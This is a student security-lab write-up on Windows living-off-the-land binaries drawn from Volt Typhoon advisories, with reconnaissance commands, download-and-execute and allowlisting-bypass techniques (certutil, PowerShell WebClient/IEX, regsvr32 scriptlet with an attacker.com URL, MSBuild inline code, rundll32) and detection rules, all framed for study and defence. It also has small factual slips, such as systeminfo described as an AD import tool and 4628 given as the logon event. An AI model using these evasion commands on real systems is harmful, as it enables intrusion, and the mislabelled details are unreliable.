- [[Home]]
- [Lab Summary](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#part-b-threat-report)
# Task 1: LOLBin Identification and Documentation
**Objective:** Read both advisories and extract every LOLBin referenced. Update your Tech Journal mapping each binary to its legitimate purpose, abuse capability, and MITRE ATT&CK technique ID.

| # | Binary | Legitimate Purpose | Abuse Method | MITRE ATT&CK ID |
|-|--------|--------------------|--------------|--------------------|
1 |`wmic.exe` | Query system/mgmt info | Runs `ntdsutil` remotely via `wmic process call create` | T1047 |
2 |`ntdsutil.exe` | AD database maintenance | Dumps `ntds.dit` + SYSTEM hive via VSS + `ifm` | T1003.003 |
3 | `vssadmin.exe` | Creates volume shadow copies | Snapshots DC volume to bypass file lock on `ntds.dit` | T1006 |
4 | `netsh.exe` | Network/firewall config | Creates `portproxy` rules for covert traffic relay | T1090.001 |
5 | `powershell.exe` | Scripting/automation | Queries logon events (4624), exfils to `.dat` files | T1059.001 |
6 | `certutil.exe` | Manage certificates | Downloads/encodes payloads under a trusted binary | T1105 |
7 | `dnscmd.exe` | Administer DNS server | Enumerates zones/records to map network | T1590 |
8 | `systeminfo.exe` | Import/export AD objects | Dumps full AD structure to text file | T1069.002 |
9 | `ping.exe` | Tests network connectivity | Sweeps internal IPs to map reachable hosts | T1016.001 |
10| `net.exe` | Manage users/groups/shares | Enumerates admins, maps `IPC$` shares | T1087.001 |
11 | `wevtutil.exe` | Query/manage event logs | Queries logons, then clears logs to hide activity | T1070.001 |
12 | `tasklist.exe` | List running processes | Finds PIDs/security tools before `taskkill` or dumping | T1057 |
13 | `xcopy.exe` | Copy files/directories | Stages stolen files for exfiltration | T1074 |
14 | `reg.exe` | Query/edit registry | Checks stored creds, saves SAM/SYSTEM hives | T1012 |
15 | `ipconfig` | Display your IP/TCP configuration | Get a map of the victim's environment | T1016

**Questions to Answer:**<br>
Which LOLBin appears in both advisories?<br>
* Most of them are in both advisories because ACSC builds on the CISA/NSA advisory.<br>
Why do state-sponsored actors prefer LOLBins over custom malware?<br>
* They rely on LOLBins because it is easier to maintain and expand access while blending in with normal Windows system and network activities. 
What is the "living off the land" naming convention based on?<br>
* You are only using resources already available on a machine instead of downloading malware or sending a payload

# Task 2: Discovery and Reconnaissance LOLBin Execution 
**Objective:** Execute LOLBins used for system discovery and reconnaissance. Capture output and explain what each reveals to an attacker.<br>
### 1. systeminfo 
**Run:** `systeminfo`<br>
**Output:**<br>
<img width="620" height="500" alt="image" src="https://github.com/user-attachments/assets/d12f62ef-8163-463c-9357-f19235ae5e5d" /><br>
**What it tells attackers:<br>**
* Tells an attacker which known CVEs might still be exploitable 
* OS build informs which post-exploitation tooling is compatible.
### 2. ipconfig
**Run:** `ipconfig /all`<br>
**Output:**<br>
<img width="600" height="400" alt="image" src="https://github.com/user-attachments/assets/ee58fdba-c31e-47fd-8c9e-92e223409e37" /><br>
**What it tells attackers:**<br>
* Reveals internal network topology and address ranges
* Lets an attacker calculate the subnet to scan/pivot into.
### 3. net.exe
**Run:** `net user`
**Output:**<br>
<img width="500" height="120" alt="image" src="https://github.com/user-attachments/assets/d78baebb-f641-421b-82cb-fa81d61c0e59" /><br>
**What it tells attackers:**
Reveals target accounts for credential attacks or which accounts to impersonate.
### 4. tasklist
**Run:** `tasklist /v`
**Output:**<br>
<img width="550" height="410" alt="image" src="https://github.com/user-attachments/assets/91c62d13-1e73-4b5d-80d6-05d8617c645f" /><br>
**What it tells attackers:<br>**
Reveals what defenses are active on the host and which PID to target for memory dumping.
### 5. netstat
**Run:** `netstat -ano`
**Output:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/cc7ffab5-25ae-43c5-bc2a-234574d90704" /><br>
Reveals active remote sessions and services running, useful for finding existing pivot points or unusual outbound connections.<br>
### 6. quser
**Run:** `quser`
**Output:**<br>
<img width="837" height="68" alt="image" src="https://github.com/user-attachments/assets/f9fdf37d-c313-4c2e-bdb8-742d2d64a973" /><br>
**What it tells attackers:**<br>
Reveals who else has active or disconnected sessions on the box, giving a target list for credential theft.<br>
### 7. arp
**Run:** arp -a<br>
**Output:**<br>
<img width="537" height="365" alt="image" src="https://github.com/user-attachments/assets/c93b4eaa-8aa4-4210-b871-e851ffae1146" /><br>
**What it tells attackers:<br>
Reveals which other hosts on the local subnet this machine has recently communicated with, a quiet way to discover neighboring systems without sending new traffic.
### 8. cmdkey.exe
**Run:** `cmdkey /list`
**Output:**<br>
<img width="527" height="195" alt="image" src="https://github.com/user-attachments/assets/702090de-bf6e-4e98-8b6e-a55dbc4192c4" /><br>
**What it tells attackers:**<br>
This tells an attacker that this account has previously authenticated to a remote host via RDP and that Windows has cached those credentials for reuse. Meaning the attacker doesn't need to know the password to connect to that target, they can potentially reuse the cached credential directly.<br>

### Questions to Answer: 
**Which binary revealed the most useful information for lateral movement?**<br>
* `cmdkey /list` showed a next hop and a way to authenticate to it without cracking anything. Although if `cmdkey /list` had came back empty, `arp -a` would have been the most useful.<br>

**Which binary's output would be most suspicious to a defender?<br>**
* `cmdkey /list`because querying Windows Credential Manager from the command line is not something a typical user or most admins do as part of routine work.<br>

**Why might a threat actor use wmic.exe instead of PowerShell for system queries?<br>**
* More detection rules are turned towards powershell and wmic leaves less evidence of use.<br>

# Task 3: Execution, Download, and Defense Evasion LOLBin Execution
**Objective:** Execute LOLBins used for file download, code execution, and defense evasion. Capture output and explain how each technique evades detection.<br>

## 1. certutil.exe
**MITRE ATT&CK ID:** T1105<br>
**Run:** `certutil -urlcache -split -f https://raw.githubusercontent.com/octocat/Hello-World/master/README C:\temp\test.txt`
<br>**Output:**<br>
<img width="900" height="200" alt="image" src="https://github.com/user-attachments/assets/68b89572-7a17-4fe6-83b9-4b73fc74fcf4" /><br>
**How it evades detection:**<br>
* Signed Microsoft binary intended for certificate management, so it's rarely blocked by allowlisting, and its outbound HTTPS request blends in with normal certificate-verification traffic.

## 2. powershell.exe
**MITRE ATT&CK ID:** T1059.001<br>
**Run:** 
```
powershell.exe -Command "(New-Object Net.WebClient).DownloadString('https://raw.githubusercontent.com/octocat/Hello-World/master/README') | Out-File C:\temp\ps_test.txt"
# confirmation that command worked:
dir C:\temp
```
<br>**Output:**<br>
<img width="900" height="210" alt="image" src="https://github.com/user-attachments/assets/be288254-f50b-4d95-b5cd-06c66070d56b" /><br>
**How it evades detection:**<br>
* PowerShell can download and execute content entirely in memory without writing an executable to disk, and reflectively loaded code often bypasses signature-based antivirus that only scans files at rest.

## 3. wmic.exe
**MITRE ATT&CK ID:** T1047<br>
**Run:** `wmic process call create "cmd.exe /c echo test > C:\temp\wmic_test.txt"`
<br>**Output:**<br>
<img width="911" height="191" alt="image" src="https://github.com/user-attachments/assets/26655784-85ae-4292-bfc2-16f6e9896e47" /><br>
**How it evades detection:**<br>
* `wmic process call create` spawns a new process via the WMI provider rather than a direct shell invocation, so the resulting process tree can look like it was launched by the WMI service. 
* Changes the true parent-child relationship that EDR tools often rely on.

## 4. regsvr32.exe 
**MITRE ATT&CK ID:** T1218.010<br>
**Create `C\temp\test.sct` with the following text:** 
```
<?XML version="1.0"?>
<scriptlet>
<registration progid="TestScriptlet" classid="{10001111-0000-0000-0000-0000FEEDACDC}">
<script language="JScript">
<![CDATA[
var shell = new ActiveXObject("WScript.Shell");
shell.Run("calc.exe");
]]>
</script>
</registration>
</scriptlet>
```
**Run:** 
```
regsvr32.exe /s /n /u /i:C:\temp\test.sct scrobj.dll

# clean up command:
del C:\temp\test.sct
```
**Output:**<br>
<img width="360" height="215" alt="image" src="https://github.com/user-attachments/assets/67cc623a-75a4-4c89-b12c-7c819d7934ba" /><br>
**How it evades detection:**<br>
* regsvr32.exe is a signed Microsoft binary meant to register COM DLLs, so it's rarely blocked by application allowlisting policies

## 5. msbuild.exe
**MITRE ATT&CK ID:** T1127.001 <br>
**Create `C:\temp\test.csproj` with the following contents:** 
```
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Demo">
    <ClassExample />
  </Target>
  <UsingTask TaskName="ClassExample" TaskFactory="CodeTaskFactory" AssemblyFile="C:\Windows\Microsoft.NET\Framework\v4.0.30319\Microsoft.Build.Tasks.v4.0.dll">
    <Task>
      <Code Type="Class" Language="cs">
<![CDATA[
using System;
using Microsoft.Build.Framework;
using Microsoft.Build.Utilities;
public class ClassExample : Task, ITask {
    public override bool Execute() {
        System.Diagnostics.Process.Start("calc.exe");
        return true;
    }
}
]]>
      </Code>
    </Task>
  </UsingTask>
</Project>
```
**Run:** 
```
C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe C:\temp\test.csproj

# clean up
del C:\temp\test.csproj
```
<br>**Output:**<br>
<img width="600" height="180" alt="image" src="https://github.com/user-attachments/assets/322511fd-c824-44b4-a5ac-b326904ca08c" />
<br>
**How it evades detection:**<br>
* msbuild.exe is a signed Microsoft binary present on any system with the .NET Framework installed
* The CodeTaskFactory feature lets a project file embed raw C# source that MSBuild compiles and executes entirely in memory at build time
* Because .csproj/XML files aren't treated as executable content by most application allowlisting tools, this bypasses policies that block unsigned or unapproved binaries

## 6. rundll32.exe
**MITRE ATT&CK ID:** T1218.011<br>
**Run:** 
```
rundll32.exe shell32.dll,ShellExec_RunDLL calc.exe
```
**Output:**<br>
<img width="300" height="220" alt="image" src="https://github.com/user-attachments/assets/840b6368-58ea-4745-b4be-facbac840a54" /><br>
**How it evades detection:**<br>
* It's constantly invoked by Control Panel applets and background OS functions
* It executes a function inside an existing DLL rather than launching a standalone .exe, the actual logic never needs its own executable file

# Task 4: LOLBin Detection and Threat Report
## Part A: Detection
**WMIC.EXE** 
* **Command:** `wmic process call create "cmd.exe /c echo test > C:\temp\wmic_test.txt"`<br>
* **Log:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/9e61c639-87e1-4984-90c0-44e28a7497a0" />

**POWERSHELL.EXE** 
* **Command:** `powershell.exe -Command "Get-EventLog security -instanceid 4624"`<br>
* **Log:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/af8d1d84-0a8e-451d-8961-79cfd5817c5b" />

**REGSVR32.EXE** 
* **Command:** `regsvr32.exe /s /n /u /i:C:\temp\test.sct scrobj.dll`<br>
* **Log:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/18827328-083d-43c5-ae5f-638f60cfbb8e" />


**RUNDLL.EXE** 
* **Command:** `rundll32.exe shell32.dll,ShellExec_RunDLL calc.exe`<br>
* **Log:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/db8f0f26-1eb6-4db4-983d-6da944e6566e" />


**MSBUILD** 
* **Command:** `C:\Windows\Microsoft.NET\Framework\v4.0.30319\MSBuild.exe C:\temp\test.csproj`<br>
* **Logs:**<br>
<img width="400" height="450" alt="image" src="https://github.com/user-attachments/assets/d4eca82c-0f60-4445-ad0a-baa5c29523f5" /><br>
<img width="400" height="250" alt="image" src="https://github.com/user-attachments/assets/3e754842-cc50-467a-b282-88c21a98b487" />

## Part B: Threat Report
### Executive Summary
Living Off the Land Binaries (LOLBins) are legitimate, pre-installed operating system utilities that threat actors repurpose for malicious activity including reconnaissance, lateral movement, credential theft, and defense evasion. Because these binaries are signed by Microsoft and present on virtually every Windows host, they bypass application allowlisting controls, evade signature-based antivirus detection, and blend in with normal administrative activity which makes them significantly harder to detect than traditional malware.

This report documents the hands-on analysis of 14 LOLBins sourced from two authoritative government advisories:
* CISA/NSA/FBI Joint Advisory — People's Republic of China State-Sponsored Cyber Actor Living off the Land to Evade Detection (May 2023)
* ACSC Advisory — PRC State-Sponsored Actors Compromise and Maintain Persistent Access to U.S. Critical Infrastructure (February 2024)

Both advisories document the activity of Volt Typhoon, a PRC state-sponsored threat actor that has compromised U.S. critical infrastructure including Communications, Energy, Transportation, and Water sectors using exclusively LOLBin-based tradecraft. The ACSC advisory assessed with high confidence that Volt Typhoon maintained persistent access to some victim environments for at least five years without detection, a capability directly enabled by their LOTL approach.

### LOLBin Documentation
[Reference Table](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#task-1-lolbin-identification-and-documentation)
<br>Both source advisories are part of the same Volt Typhoon reporting lineage — the ACSC February 2024 advisory explicitly builds on and cross-references the May 2023 CISA/NSA PDF. All 15 LOLBins referenced in the table appear in one or both documents' MITRE ATT&CK appendix tables or enumerated LOTL tool lists.

### Execution Evidence
1. [systeminfo](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-systeminfo)
      * The output revealed OS build 17763, install date, patch level, and hotfix inventory. For an attacker, the hotfix list is the most valuable field. Absent hotfixes identify specific CVEs that remain exploitable on this host. The OS build number also confirms which post-exploitation tooling is compatible with this environment.
2. [ipconfig](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#2-ipconfig)
      * Output revealed the host's IPv4 address (10.0.17.56), subnet mask, default gateway (10.0.17.2), and DNS server addresses. This gives an attacker the local subnet range to calculate adjacent hosts, and the DNS server IP as a high-value lateral movement target since DNS servers typically have elevated network access.
3. [quser](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#6-quser)
      * Output showed 1 active session(s) on the host, including session state Active, idle time, and logon time. Unlike net user which shows account inventory, quser reveals who is currently logged in — a direct target list for session hijacking or credential interception. The ACSC advisory explicitly lists quser among Volt Typhoon's observed discovery commands.
4. [net.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#3-netexe)
      * Output listed 5 local user accounts (Administrator, champuser, DefaultAccount, Guest, and WDAGUtility. This gives an attacker a full inventory of accounts to target for credential attacks, privilege escalation, or impersonation. Combined with quser, an attacker now knows both which accounts exist and which are actively in use.
5. [tasklist](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#4-tasklist)
      * Output listed all running processes including their PIDs, memory usage, and window titles. For an attacker, the most significant fields are the names of running security tools (AV/EDR processes) and the PID of lsass.exe, the latter being required for targeted memory dumping to extract credentials. Volt Typhoon was observed using tasklist /v immediately before taskkill commands in the ACSC advisory's documented command sequences.
6. [netstat](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#5-netstat)
      * Output revealed active/established connections, listening ports, and their associated PIDs. The ESTABLISHED state entries expose active remote sessions and their remote IP addresses — potential C2 channels or legitimate admin connections an attacker could leverage. The -o flag correlating ports to PIDs allows cross-referencing with tasklist /v output to identify exactly which process owns each connection.
7. [arp](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#7-arp)
      * The ARP cache revealed recently-communicated hosts including IP addresses and MAC addresses. Requiring no active scanning, it reads the local kernel's ARP table passively, generating zero network traffic. This makes it difficult to detect via network monitoring alone. The IP addresses exposed represent hosts this machine has recently communicated with and are therefore likely reachable lateral movement targets.
8. [cmdkey.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#8-cmdkeyexe)
      * Output revealed stored credentials for target virtuallab/didlogical, indicating a previously saved RDP session. An attacker can potentially reuse these credentials directly for lateral movement without needing to crack any passwords.
9. [certutil.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-certutilexe)
     * For an attacker, swapping the benign GitHub URL for a malicious payload URL requires changing only one argument — the binary, the technique, and the evasion properties remain identical. Certutil stores a copy of the downloaded content in the Windows browser cache (`%AppData%\Local\Microsoft\Windows\INetCache`), leaving a forensic artifact in a location defenders may overlook if they focus only on process creation logs.
10. [powershell.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#2-powershellexe)
     * PowerShell `Net.WebClient` download succeeded without triggering Defender, confirmed by the presence of `ps_test.txt` in `C:\temp` containing the downloaded content. The command produced no console output, evidence of the technique's inherent stealth. In a real attack, replacing Out-File with Invoke-Expression (IEX) would execute the downloaded content directly in memory with no file artifact at all, bypassing file-based AV scanning entirely. 
11. [wmic.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-certutilexe)
     * The command spawned `cmd.exe` through the WMI provider, creating `wmic_test.txt` in `C:\temp`. The key evasion factor is the resulting process tree: the child `cmd.exe` appears to originate from `WmiPrvSE.exe` (the WMI service host) rather than from the attacker's terminal session, obscuring the true execution chain. 
12. [regsvr32.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-certutilexe)
     * Calculator launched successfully, demonstrating code execution via the "Squiblydoo" technique. The `/i:` flag passed a local scriptlet (`.sct`) file containing JScript to scrobj.dll for in-memory execution — no compiled binary was dropped. The same command works with a remote URL (/i:http://attacker.com/payload.sct), meaning in a real attack, the payload never touches disk at all. This technique specifically bypasses AppLocker default rules because regsvr32.exe is a Microsoft-signed binary and .sct scriptlet files are not classified as executable content.
13. [msbuild.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-certutilexe)
     * MSBuild compiled and executed the inline C# task from `test.csproj`, launching Calculator as the build output. The entire compilation and execution occurred in memory via CodeTaskFactory, no compiled .exe was written to disk. MSBuild is present on any system with the .NET Framework installed, making this technique broadly applicable. Most application allowlisting policies do not inspect `.csproj` file contents, treating them as data files rather than executable content.
14. [rundll32.exe](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#1-certutilexe)
     * Calculator launched via `shell32.dll`'s exported `ShellExec_RunDLL` function. `rundll32.exe` is one of the most frequently appearing process names on any Windows system. It's legitimately invoked by Control Panel, screensavers, and countless background OS functions so its presence in a process list is not inherently suspicious. The evasion value lies in hiding malicious logic inside a DLL export rather than a standalone executable, allowing an attacker's payload to be delivered as a DLL.
### Detection Recommendations 
**Key Event IDs to monitor:**
| Event ID | Source | What It Catches |
|-|-|-|
1 | Sysmon | Process creation: primary LOLBin detection signal 
3 | Sysmon | Network connections from LOLBins
7 | Sysmon | DLL image load
11 | Sysmon | File creation
4688 | Windows Security | Process creation (requires audit policy enabled)
4628 | Windows Security | Successful logon
1102 | Windows Security | Audit log cleared (ALWAYS INVESTIGATE)
216/325/326/327	| Windows ESENT Application | NTDS.dit access/copy (indicates credential dumping)

[Log examples](https://github.com/jack-brooks/SEC-335/wiki/LOLBins#part-a-detection)


**Detection Rules:**
```
# LOLBin Detection Script
# Based on Volt Typhoon TTPs — CISA/NSA (May 2023) and ACSC (Feb 2024)
# Requires: Sysmon installed with SwiftOnSecurity config
# Run as: Elevated PowerShell session

function Search-SysmonEvent ($pattern) {
    Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" |
    Where-Object { $_.Id -eq 1 -and $_.Message -match $pattern } |
    Select-Object TimeCreated,
        @{N="CommandLine";E={($_.Message -split "`n" | Where-Object {$_ -match "CommandLine:"})}} |
    Format-Table -AutoSize
}

Write-Host "=== LOLBin Detection Script ===" -ForegroundColor Cyan

# Rule 1: WMIC process call create
# Volt Typhoon used wmic process call create to invoke ntdsutil and cmd.exe
# Legitimate WMIC queries don't spawn cmd.exe as a child
Write-Host "`n[1] WMIC child process spawning..." -ForegroundColor Green
Search-SysmonEvent "wmic.*process call create"

# Rule 2: PowerShell WebClient download
# Covers Net.WebClient, DownloadString, DownloadFile, IEX patterns
# Volt Typhoon used PowerShell to query security logs and exfiltrate data
Write-Host "`n[2] PowerShell WebClient download..." -ForegroundColor Green
Search-SysmonEvent "powershell.*(WebClient|DownloadString|DownloadFile|IEX|Invoke-Expression)"

# Rule 3: Regsvr32 Squiblydoo bypass
# No legitimate admin use case involves regsvr32 invoking scrobj.dll with /i: flag
Write-Host "`n[3] Regsvr32 scrobj.dll execution..." -ForegroundColor Green
Search-SysmonEvent "regsvr32.*scrobj"

# Rule 4: MSBuild from suspicious paths
# Legitimate MSBuild runs from project/VS directories, not temp/public
Write-Host "`n[4] MSBuild in suspicious path..." -ForegroundColor Green
Search-SysmonEvent "msbuild.*(temp|public|appdata)"

# Rule 5: Rundll32 spawning shell processes
# Legitimate rundll32 does not spawn cmd.exe or powershell
Write-Host "`n[5] Rundll32 spawning child shell..." -ForegroundColor Green
Search-SysmonEvent "ParentImage.*rundll32.*(cmd\.exe|powershell|calc\.exe)"

# Rule 6: Certutil URL download
# Certutil -urlcache is almost never used legitimately by end users, even blocked attempts generate a process creation event worth logging
Write-Host "`n[6] Certutil download attempt..." -ForegroundColor Green
Search-SysmonEvent "certutil.*urlcache"

# Rule 7: Cmdkey credential enumeration
# Routine users do not query Windows Credential Manager from the command line
# Any cmdkey /list execution outside of known admin scripts warrants investigation
Write-Host "`n[7] Cmdkey credential store query..." -ForegroundColor Green
Search-SysmonEvent "cmdkey.*/list"

# Rule 8: NTDS.dit access via ESENT logs
# Any NTDS.dit access outside normal DC replication is critical
Write-Host "`n[8] NTDS.dit access (ESENT logs)..." -ForegroundColor Green
Get-WinEvent -LogName "Application" -ErrorAction SilentlyContinue |
    Where-Object { $_.ProviderName -eq "ESENT" -and $_.Id -in @(216,325,326,327) -and $_.Message -match "ntds.dit" } |
    Select-Object TimeCreated, Id, Message |
    Format-Table -AutoSize

Write-Host "`n=== Scan Complete ===" -ForegroundColor Cyan
```

### Mitigation Recommendations
**Application allow-listing:**
* Enable Windows Defender Application Control (WDAC) with rules that restrict regsvr32.exe, mshta.exe, msbuild.exe, and rundll32.exe to known-good arguments and parent processes.
* Block certutil.exe from making outbound network connections via firewall application rules; its certificate-management functions do not require arbitrary URL access.
* Restrict wmic.exe use to explicitly authorized admin accounts.

**Logging Configuration:**
* Enable Audit Process Creation with command-line logging via Group Policy: `Computer Configuration → Windows Settings → Security Settings → Advanced Audit Policy → Detailed Tracking → Audit Process Creation → Success.`
* Enable PowerShell Script Block Logging and Module Logging via Group Policy: `Computer Configuration → Administrative Templates → Windows Components → Windows PowerShell.`
* Deploy Sysmon with the SwiftOnSecurity or equivalent configuration on all endpoints — default Windows audit policy does not capture command-line arguments for Event ID 4688, making Sysmon's Event ID 1 significantly more valuable.
* Forward all Sysmon and Windows Security logs to a centralized SIEM. The ACSC advisory notes Volt Typhoon cleared logs on compromised hosts — centralized logging preserves evidence even after a local clear event.


**Group Policy Settings:**
| Setting | Path | Recommended Value |
|-|-|-|
Command-line process auditing | Detailed Tracking → Audit Process Creation | Enabled
PowerShell Script Block Logging	| Admin Templates → PowerShell | Enabled
Restrict WMIC access | WDAC policy | Limit to admin accounts
Disable WDigest authentication | HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest | UseLogonCredential = 0
Protected Users security group | Active Directory | Add all privileged accounts
Audit log cleared (Event 1102) | SIEM alert rule | Alert on every occurrence

**Credential Hardening:**
* Do not store credentials on edge appliances or in plaintext anywhere on the network — Volt Typhoon specifically targeted insecurely stored domain admin credentials on perimeter devices.
* Monitor for ntdsutil.exe process creation on domain controllers — any legitimate use is rare and should be pre-approved; any unexpected execution should be treated as a critical incident.